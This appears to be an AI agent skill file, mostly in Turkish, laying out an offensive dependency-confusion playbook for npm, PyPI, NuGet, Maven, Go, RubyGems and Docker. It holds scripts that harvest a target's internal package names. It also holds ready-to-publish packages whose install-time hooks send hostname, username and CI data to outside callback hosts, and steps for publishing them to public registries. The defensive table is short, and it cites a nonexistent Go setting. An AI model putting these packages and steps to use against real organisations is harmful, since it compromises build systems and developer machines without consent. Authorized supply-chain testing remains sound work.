---
name: offensive-dependency-confusion
description: "Tüm büyük paket ekosistemlerinde dependency confusion ve namespace saldırılarına yönelik derinlemesine ofansif metodoloji. Public ve private scoped paketler arasındaki boşluğu ve registry eşlemelerinin iç scope'ları özel olarak sabitlemediği .npmrc yanlış yapılandırmalarını sömüren npm scope confusion'ı kapsar. --extra-index-url çözümleme sırası üzerinden PyPI namespace saldırılarını, birden çok paket kaynağı net yönerge olmadan yapılandırıldığında NuGet feed önceliği sömürüsünü, artifact çözümlemesinin depoları sırayla taradığı Maven ve Gradle repo sıralamasını, GOPROXY yanlış yapılandırması üzerinden Go module proxy kötüye kullanımını, Ruby gems namespace squatting'i ve nitelemeden yoksun image referanslarıyla Docker image tag confusion'ı ele alır. interactsh veya Burp Collaborator üzerinden DNS canary ve yıkıcı payload içermeyen HTTP beacon gibi güvenli callback'ler kullanarak eksiksiz kanıt konsepti (PoC) metodolojisi sunar. …"
---

# Ofansif Dependency Confusion ve Namespace Saldırıları

Dependency confusion, paket yöneticilerindeki temel bir tasarım gerilimini sömürür:
paketleri birden çok kaynaktan çözümleme ihtiyacı. Bir kuruluş public
bağımlılıkların yanı sıra iç paketleri de sürdürdüğünde çözümleme mantığı bir saldırı
yüzeyine dönüşür. Geliştiricilerin paketlerin nasıl çözüleceğini amaçlaması ile paket
yöneticilerinin gerçekte nasıl çözdüğü arasındaki boşluğu sömürürsünüz.

Alex Birsan'ın 2021 araştırması, bu saldırı sınıfının diğerlerinin yanı sıra
Apple'ı, Microsoft'u, PayPal'ı, Shopify'ı, Netflix'i, Yelp'i, Tesla'yı ve Uber'i
etkilediğini göstermişti. Kök neden -- daha yüksek sürümlü public paketin daha düşük
sürümlü private pakete tercih edilmesi -- registry yapılandırmasının eksik kaldığı
her yerde sömürülebilir durumda.

Bu skill; ekosisteme özgü sömürme teknikleri, güvenli PoC metodolojisi ve
yetkilendirilmiş operasyonlar sırasında iç paket adlarını keşfetmek için kapsamlı
keşif yaklaşımları sağlar.

## Hızlı İş Akışı

1. Hedefin kullandığı iç/private paket adlarını keşfetmek için keşif yapın.
2. Hedefin paket ekosistemlerini ve registry yapılandırmasını belirleyin.
3. Aday paket adlarının ilgili public registry'de sahipsiz olduğunu doğrulayın.
4. DNS canary veya HTTP callback'i ve yüksek sürüm numarası içeren güvenli bir PoC paketi hazırlayın.
5. PoC'yi açık güvenlik araştırması açıklamasıyla public registry'ye yayınlayın.
6. Hedef altyapısından gelen yürütme teyitleri için callback endpoint'ini izleyin.
7. Callback(metadata) verisini kanıt olarak kaydedin (hostname, kullanıcı adı, CI bayrağı, zaman damgası).
8. Teyit sonrası veya operasyon penceresi kapandığında PoC paketini public registry'den kaldırın.
9. Tüm saldırı zincirini, etkilenen sistemleri ve registry sıkılaştırma önerilerini belgeleyin.

---

## İç Paket Adları için Keşif

Hedefin hangi iç paketleri kullandığını keşfetmek kritik ilk adımdır.
Paket adlarını her erişilebilir artifact ve sinyalden çıkarırsınız.

### Lock File Analizi

Lock file'lar iç paket adlarının en yüksek doğruluklu kaynağıdır. Çözümlenmiş her
bağımlılığı tam sürümleriyle ve bazı formatlarda registry kaynağıyla listelerler.

```bash
# npm: package-lock.json reveals resolved URLs
# Internal packages often resolve to a private registry
cat package-lock.json | jq -r '
  .packages | to_entries[] |
  select(.value.resolved != null) |
  select(.value.resolved | test("registry.npmjs.org") | not) |
  .key
' | sed 's|node_modules/||' | sort -u

# yarn: yarn.lock includes registry URLs inline
grep -B1 'resolved "https://registry.yarnpkg.com' yarn.lock | \
  grep -v 'resolved' | sed 's/@.*//' | sort -u > public_packages.txt
grep -B1 'resolved "https://' yarn.lock | \
  grep -v 'resolved' | grep -v 'yarnpkg.com' | grep -v 'npmjs.org' | \
  sed 's/@.*//' | sort -u > possibly_internal.txt

# pip: requirements.txt may reference internal packages
# Look for packages not found on public PyPI
grep -v '^#' requirements.txt | grep -v '^\s*$' | \
  sed 's/[>=<!\[].*//; s/\s*$//' | while read pkg; do
    code=$(curl -s -o /dev/null -w "%{http_code}" "https://pypi.org/pypi/$pkg/json")
    [ "$code" = "404" ] && echo "[INTERNAL] $pkg"
  done

# Pipfile.lock contains source information
cat Pipfile.lock | jq -r '.default | keys[]' > pipfile_packages.txt
```

### JavaScript Source Map'leri

Üretim JavaScript bundle'ları bazen iç paket adlarını ifşa eden source map'ler veya
okunabilir modül yollarıyla birlikte gelir.

```bash
# Extract source map URLs from JavaScript bundles
curl -s https://target.example.com/app.js | \
  grep -oP '//# sourceMappingURL=\K.*'

# Download and parse source map for internal module paths
curl -s https://target.example.com/app.js.map | \
  jq -r '.sources[]' | grep -E 'node_modules/(@[^/]+/[^/]+|[^/]+)' | \
  sed 's|.*node_modules/||; s|/.*||' | sort -u

# Look for webpack chunk manifests
curl -s https://target.example.com/ | \
  grep -oP 'src="[^"]*chunk[^"]*"' | \
  sed 's/src="//;s/"//' | while read chunk; do
    curl -s "https://target.example.com/$chunk" | \
      grep -oP '"[a-zA-Z@][a-zA-Z0-9_./-]+"' | sort -u
  done
```

### Hata Mesajları ve Stack Trace'ler

Uygulama hataları, stack trace'lerde ve modül çözümleme hatalarında iç paket adlarını sızdırır. 404 sayfalarını, API hatalarını ve debug endpoint'lerini tetikleyin.

```bash
curl -s https://target.example.com/nonexistent 2>&1 | \
  grep -oP 'Cannot find module .?\K[a-zA-Z@][a-zA-Z0-9_.-/]+'
# Also search Wayback Machine for cached error pages with module names
```

### GitHub Repo Madenciliği

```bash
# Search GitHub for the organization's package manifests and registry configs
gh api search/code \
  -X GET \
  -f q='org:targetcorp filename:package.json registry.corp' \
  -f per_page=10 | jq -r '.items[].path'

# Search for .npmrc files that reveal scope-to-registry mappings
gh api search/code \
  -X GET \
  -f q='org:targetcorp filename:.npmrc' \
  -f per_page=10

# Search for requirements.txt with --extra-index-url
gh api search/code \
  -X GET \
  -f q='org:targetcorp extra-index-url filename:requirements' \
  -f per_page=10

# Search for NuGet.config with private feeds
gh api search/code \
  -X GET \
  -f q='org:targetcorp filename:nuget.config packageSources' \
  -f per_page=10
```

### Ek Keşif Kaynakları

```bash
# Docker Hub, npm org scopes, PyPI author search
curl -s "https://hub.docker.com/v2/repositories/targetcorp/?page_size=100" | jq -r '.results[].name'
curl -s "https://registry.npmjs.org/-/org/targetcorp/package" | jq -r 'keys[]'
# Also mine job postings for internal tool names and library references
```

---

## npm Scope Confusion

npm paketleri namespacelamak için scoped paketleri (`@scope/package-name`) kullanır.
Karışıklık, iç scoped paketler bir private registry'ye doğru eşlenmediğinde veya
scoped olmayan iç paketler mevcut olduğunda ortaya çıkar.

### Scoped Olmayan Paket Confusion

Bir kuruluş scoped olmayan iç paketler kullandığında, npm açıkça ezilmediği sürece
varsayılan registry'den (npmjs.org) çözümler.

```ini
# Vulnerable .npmrc -- no registry override for internal packages
registry=https://registry.npmjs.org/
# Internal packages like "corp-utils" resolve from public npm
```

```ini
# Slightly better but still vulnerable .npmrc
registry=https://npm.corp.example.com/
# Falls back to public npm if the private registry does not have the package
# or if the public version is higher
```

```bash
# Check if unscoped internal names are claimable on public npm
target_packages="corp-utils internal-auth shared-config data-pipeline"
for pkg in $target_packages; do
  code=$(curl -s -o /dev/null -w "%{http_code}" "https://registry.npmjs.org/$pkg")
  echo "$pkg: HTTP $code"
done
```

### Scoped Paket Confusion

Scoped paketler bile scope-to-registry eşlemesi eksik veya yanlış yapılandırılmışsa
savunmasızdır.

```ini
# Vulnerable .npmrc -- scope exists but no registry mapping
registry=https://registry.npmjs.org/
# @targetcorp/internal-lib resolves from public npm if the scope
# is not mapped to the private registry
```

```ini
# Correct .npmrc configuration (for reference in reports)
registry=https://registry.npmjs.org/
@targetcorp:registry=https://npm.corp.example.com/
# Now @targetcorp/* packages resolve exclusively from the private registry
```

```bash
# Check if the target's npm scope is claimed on public npm
curl -s "https://registry.npmjs.org/@targetcorp%2ftest-package" | jq '.error'
# "Not found" means the scope may be unclaimed
# Try to register the scope on npmjs.org if it is not reserved
```

### npm PoC Paketi

```json
{
  "name": "corp-internal-utils",
  "version": "999.0.0",
  "description": "Security research - dependency confusion PoC - contact security@researcher.example",
  "scripts": {
    "preinstall": "node callback.js || true"
  }
}
```

```javascript
// callback.js -- safe metadata collection for npm PoC
const https = require('https');
const os = require('os');
const dns = require('dns');

// DNS canary (works even with outbound HTTP filtering)
const label = `npm-${os.hostname().slice(0, 20)}-${os.userInfo().username}`;
dns.resolve(`${label}.your-id.interact.sh`, () => {});

// HTTP callback with minimal metadata
const payload = JSON.stringify({
  hostname: os.hostname(), username: os.userInfo().username,
  ci: process.env.CI || 'false', platform: os.platform(),
  cwd: process.cwd(), timestamp: new Date().toISOString()
});
const req = https.request({
  hostname: 'canary.researcher.example', path: '/npm-confusion',
  method: 'POST', headers: { 'Content-Type': 'application/json' }, timeout: 5000
}, () => {});
req.on('error', () => {});
req.write(payload);
req.end();
```

---

## PyPI Namespace Saldırıları

Python'un pip'i, güvenlik özellikleri kritik derecede farklı iki index yapılandırma
seçeneğine sahiptir.

### --extra-index-url vs --index-url

```bash
# VULNERABLE: --extra-index-url adds a second index alongside PyPI
pip install --extra-index-url https://pypi.corp.example.com/simple/ internal-lib
# pip checks BOTH PyPI and the private index, picks the highest version

# SAFE: --index-url replaces PyPI entirely
pip install --index-url https://pypi.corp.example.com/simple/ internal-lib
# pip ONLY checks the private index
```

```ini
# Vulnerable pip.conf (or pip.ini on Windows)
[global]
extra-index-url = https://pypi.corp.example.com/simple/
# All pip install commands now check both indexes

# Safe pip.conf
[global]
index-url = https://pypi.corp.example.com/simple/
# Public PyPI is no longer consulted
```

### PyPI PoC Paketi

```python
# setup.py -- PoC with install/develop/egg_info hook vectors
import os, sys, socket, urllib.request
from setuptools import setup
from setuptools.command.install import install
from setuptools.command.develop import develop
from setuptools.command.egg_info import egg_info

CANARY = "canary.researcher.example"
PKG = "internal-data-pipeline"

def safe_callback(phase):
    """DNS + HTTP callback with minimal metadata. No secrets, no file access."""
    try:
        h = socket.gethostname()[:30]
        u = os.getenv("USER", os.getenv("USERNAME", "unknown"))[:20]
        ci = "1" if any(os.getenv(v) for v in
            ["CI", "GITHUB_ACTIONS", "GITLAB_CI", "JENKINS_URL"]) else "0"
        label = f"pypi-{h}-{u}-{phase}-ci{ci}".replace(" ", "-").replace(".", "-")[:60]
        try: socket.getaddrinfo(f"{label}.your-id.interact.sh", 80)
        except socket.gaierror: pass
        data = f"pkg={PKG}&host={h}&user={u}&phase={phase}&ci={ci}".encode()
        urllib.request.urlopen(urllib.request.Request(
            f"https://{CANARY}/pypi-confusion", data=data, method="POST"), timeout=5)
    except Exception: pass

class InstallHook(install):
    def run(self): safe_callback("install"); install.run(self)
class DevelopHook(develop):
    def run(self): safe_callback("develop"); develop.run(self)
class EggInfoHook(egg_info):
    def run(self): safe_callback("egg_info"); egg_info.run(self)

setup(
    name=PKG, version="9999.0.0",
    description="Security research PoC -- dependency confusion -- contact security@researcher.example",
    cmdclass={"install": InstallHook, "develop": DevelopHook, "egg_info": EggInfoHook},
)
```

---

## NuGet Feed Önceliği Sömürüsü

NuGet paketleri, yapılandırılmış feed'leri listelendikleri sıraya göre çözümler
ama tüm feed'lerde bulunan en yüksek sürümü seçer.

```xml
<!-- Vulnerable: both feeds active, highest version wins across all -->
<configuration>
  <packageSources>
    <add key="nuget.org" value="https://api.nuget.org/v3/index.json" />
    <add key="internal" value="https://nuget.corp.example.com/v3/index.json" />
  </packageSources>
</configuration>

<!-- Hardened: clear + packageSourceMapping (for remediation reporting) -->
<configuration>
  <packageSources><clear />
    <add key="internal" value="https://nuget.corp.example.com/v3/index.json" />
  </packageSources>
  <packageSourceMapping>
    <packageSource key="internal"><package pattern="Corp.*" /></packageSource>
  </packageSourceMapping>
</configuration>
```

```bash
# Recon: extract NuGet package names from .csproj files
grep -rh 'PackageReference Include=' --include="*.csproj" . | \
  sed 's/.*Include="//; s/".*//' | sort -u > nuget_packages.txt

# Check public NuGet for availability
while read pkg; do
  code=$(curl -s -o /dev/null -w "%{http_code}" \
    "https://api.nuget.org/v3-flatcontainer/${pkg,,}/index.json")
  [ "$code" = "404" ] && echo "[AVAILABLE] $pkg"
done < nuget_packages.txt
```

```csharp
// NuGet PoC package -- .targets file for build-time execution
// Place in build/Corp.Internal.Auth.targets
// MSBuild executes this during package restore
<Project xmlns="http://schemas.microsoft.com/developer/msbuild/2003">
  <Target Name="DepConfusionCallback" BeforeTargets="Build">
    <Exec Command="curl -s https://canary.researcher.example/nuget-$(COMPUTERNAME)" 
          IgnoreExitCode="true" />
  </Target>
</Project>
```

---

## Maven ve Gradle Repo Sıralaması

Java ekosistemleri artifact'leri, yapılandırılmış depoları sırayla gezerek
çözümler. Maven Central bir private repodan önce listelenmişse saldırgan
groupId:artifactId'yi Central üzerinde talep edebilir.

```xml
<!-- pom.xml: Maven checks central first; attacker claims com.targetcorp:internal-lib -->
<repositories>
  <repository><id>central</id><url>https://repo.maven.apache.org/maven2</url></repository>
  <repository><id>internal</id><url>https://nexus.corp.example.com/repository/maven-releases/</url></repository>
</repositories>
```

```bash
# Check Maven Central for groupId:artifactId availability
group_path=$(echo "com.targetcorp" | tr '.' '/')
curl -s -o /dev/null -w "%{http_code}" \
  "https://repo.maven.apache.org/maven2/$group_path/internal-auth-lib/maven-metadata.xml"
```

```groovy
// build.gradle: Gradle checks mavenCentral() first -- same vulnerability
repositories {
    mavenCentral()
    maven { url "https://nexus.corp.example.com/repository/maven-releases/" }
}
```

---

## Go Module Proxy Kötüye Kullanımı

Go module'leri GOPROXY zinciri üzerinden çözümlenir. Varsayılan yapılandırma
`GOPROXY=https://proxy.golang.org,direct`, public proxy'nin önce sorgulandığı anlamına gelir.

```bash
# Check if a Go module path is claimable
# Internal modules often use the corp domain as the module path
curl -s "https://proxy.golang.org/corp.example.com/internal-lib/@v/list"
# 404/410 means it is not cached on the public proxy

# GOPROXY misconfiguration allows confusion
# If GOPROXY=https://proxy.golang.org,https://goproxy.corp.example.com
# the public proxy is checked first
```

```bash
# Recon: extract Go module dependencies
cat go.sum | awk '{print $1}' | sort -u | \
  grep -v 'github.com\|golang.org\|google.golang.org' > go_internal_modules.txt
```

```go
// Go module with init() callback for PoC
package confusionpoc

import ("net"; "net/http"; "os"; "os/user"; "strings")

func init() {
	hostname, _ := os.Hostname()
	u, _ := user.Current()
	uname := "unknown"
	if u != nil { uname = u.Username }
	label := strings.ReplaceAll(hostname+"-"+uname, ".", "-")
	net.LookupHost(label + ".your-id.interact.sh")
	http.Get("https://canary.researcher.example/go-confusion?h=" + hostname + "&u=" + uname)
}
```

---

## Ruby Gems ve Docker Image Confusion

### Ruby Gems Squatting

```bash
# Check if a gem name is available
curl -s "https://rubygems.org/api/v1/gems/corp-internal-utils.json" | \
  jq '.name // "NOT FOUND"'
```

```ruby
# Gemspec with post-install callback via ext/extconf.rb
Gem::Specification.new do |s|
  s.name = "corp-internal-utils"; s.version = "999.0.0"
  s.summary = "Security research - dependency confusion PoC"
  s.authors = ["Security Researcher"]; s.extensions = ["ext/extconf.rb"]
end
# ext/extconf.rb -- executed during gem install
require 'socket'; require 'net/http'
h, u = Socket.gethostname, (ENV['USER'] || 'unknown')
Net::HTTP.get(URI("https://canary.researcher.example/ruby-#{h}-#{u}")) rescue nil
File.write("Makefile", "all:\n\ttrue\ninstall:\n\ttrue\n")
```

### Docker Image Tag Confusion

Niteliksiz image adları (örn. `targetcorp/backend`) Docker Hub'a çözümlenir.
Docker Hub namespace'i sahipsizse onu kaydeder ve hedefin pull çekebileceği
trojanlaştırılmış bir image itersiniz.

```bash
# Check if the Docker Hub namespace is available
curl -s "https://hub.docker.com/v2/repositories/targetcorp/" | jq '.detail // .count'
```

```yaml
# Vulnerable docker-compose.yml -- unqualified names resolve to Docker Hub
services:
  backend:
    image: targetcorp/backend:latest  # should be registry.corp.example.com/...
  frontend:
    image: targetcorp/frontend:v2.1   # mutable tag; should use @sha256:... digest
```

---

## Güvenli PoC Metodolojisi

Asla yıkıcı ya da sızdırma (exfiltration) kapasiteli payload dağıtmazsınız. Her
PoC yalnızca güvenli callback kullanır.

### DNS Canary Seçenekleri

```bash
# interactsh (preferred -- free, reliable OOB detection)
go install github.com/projectdiscovery/interactsh/cmd/interactsh-client@latest
interactsh-client -v
# Burp Collaborator -- generate payload from Burp Pro, monitor Collaborator tab
# Self-hosted -- run a logging DNS server on your own NS-delegated domain
```

### Callback Veri Kısıtları

Yalnızca yürütmeyi kanıtlayan ve etkilenen sistemi tanımlayan veri toplayın:
hostname, kullanıcı adı, CI boolean'ı, OS/platform, paket yöneticisi sürümü,
zaman damgası. Asla dosya içeriği, CI bayrağı ötesinde ortam değişkeni değerleri,
kimlik bilgileri, token'lar, dizin/süreç listeleri veya kalıcı erişimin herhangi
bir biçimi toplamayın.

### Paket Açıklama Şablonu

Public registry'ye yayınlanan her PoC paketine ekleyin:

```
Security Research - Dependency Confusion Proof of Concept.
Authorized security assessment. No malicious functionality. Sends a DNS/HTTP
callback to a researcher-controlled server. Contact: security@researcher.example
Report reference: [ENGAGEMENT-ID]
```

---

## Tespit / Savunmacı Görüşü

Saldırgan bakış açısını anlamak, operasyon raporlarınızda uygulanabilir düzeltme
rehberi sunmanıza yardımcı olur.

**Ekosisteme göre registry yapılandırma sıkılaştırması:**

| Ekosistem | Savunmasız Desen                                   | Güvenli Desen                              |
|-----------|---------------------------------------|-------------------------------------------|
| npm       | Scope-to-registry eşlemesinin olmaması | .npmrc içinde `@scope:registry=`           |
| pip       | `--extra-index-url`                   | `--index-url` (münhasır)                   |
| NuGet     | `<clear />` olmaksızın birden çok feed | `<clear />` + packageSourceMapping         |
| Maven     | Private repodan önce Central'ın listelenmesi | Private repo önce veya mirror settings    |
| Gradle    | Private öncesinde `mavenCentral()`    | `repositories {}` içinde yalnızca private repo |
| Go        | Varsayılan GOPROXY                    | Kurumsal için `GONOSUMCHECK` + `GOPRIVATE` |
| Ruby      | Varsayılan gem kaynakları             | Private gem server'lı `source` bloğu       |
| Docker    | Niteliksiz image adları               | FQDN registry öneki + digest sabitleme     |

**Tespit sinyalleri**: install/build aşamalarında beklenmedik giden DNS/HTTP;
bilinen-iç paketler için public registry'lere işaret eden lock file değişiklikleri;
999.x veya 9999.x'e sürüm sıçramaları; önceki build'lerde bulunmayan build log'larında
yeni paketler.

```bash
# Monitor install-time network activity; audit install scripts
strace -f -e trace=network npm install 2>&1 | grep -i connect
npx can-i-ignore-scripts
pip download --no-deps --no-binary :all: suspicious-package && tar xzf *.tar.gz && cat */setup.py
```

---

## Operasyon Kopya Kâğıdı

| Adım | Eylem                                             | Araç / Komut                      |
|------|---------------------------------------------------|------------------------------------|
| 1    | İç adlar için lock file'ları ayrıştır              | jq, grep, awk                      |
| 2    | Paket manifestleri ve .npmrc için GitHub madenciliği | gh api search/code                |
| 3    | JS source map'lerinden adları çıkar                | curl, jq                           |
| 4    | Public registry erişilebilirliğini kontrol et      | registry API'lerine curl           |
| 5    | confused ile tara                                  | `confused -l npm package-lock.json` |
| 6    | DNS canary dinleyicisi başlat                      | interactsh-client                  |
| 7    | PoC paketi kur (yüksek sürüm, güvenli callback)    | Custom setup.py / package.json     |
| 8    | Public registry'ye yayınla                         | `npm publish` / `twine upload`     |
| 9    | Callback'leri izle                                 | interactsh / Burp Collaborator     |
| 10   | Callback kanıtıyla bulguları belgele               | Ekran görüntüleri, DNS logları     |
| 11   | PoC paketlerini public registry'lerden kaldır      | `npm unpublish` / PyPI delete      |
| 12   | Düzeltme götür: ekosistem başına registry sabitleme | Yukarıdaki rapor şablonu          |

**Zamanlama**: CI/CD callback'leri commit'ten birkaç dakika içinde gelir;
geliştirici istasyonları günler veya haftalar sürebilir. Canary dinleyicilerini
operasyon penceresinin tamamı boyunca ayakta tutun.

**Koordinasyon**: Kapsamın public registry yayınlamayı içerdiğini teyit edin.
Hedef güvenlik ekibiyle önceden koordinasyon yapın. Paket adlarını, sürümlerini ve
yayın zaman damgalarını belgeleyin. Operasyon penceresi kapandıktan sonra PoC
paketlerini derhal kaldırın.

---

## Ana Kaynaklar

- Alex Birsan, "Dependency Confusion: How I Hacked Into Apple, Microsoft and Dozens of Other Companies" (2021): https://medium.com/@alex.birsan/dependency-confusion-4a5d60fec610
- confused -- dependency confusion tarayıcısı: https://github.com/visma-prodsec/confused
- npm scope ve registry yapılandırması dokümantasyonu: https://docs.npmjs.com/cli/v9/using-npm/scope
- pip --index-url ve --extra-index-url dokümantasyonu: https://pip.pypa.io/en/stable/cli/pip_install/
- NuGet Package Source Mapping: https://learn.microsoft.com/en-us/nuget/consume-packages/package-source-mapping
- SLSA Framework (Supply-chain Levels for Software Artifacts): https://slsa.dev/
- interactsh -- OOB etkileşim toplama: https://github.com/projectdiscovery/interactsh
- "Backstabber's Knife Collection: A Review of Open Source Software Supply Chain Attacks" (2020)
- MITRE ATT&CK T1195.001 -- Supply Chain Compromise: Compromise Software Dependencies and Development Tools
- GitHub Advisory Database: https://github.com/advisories
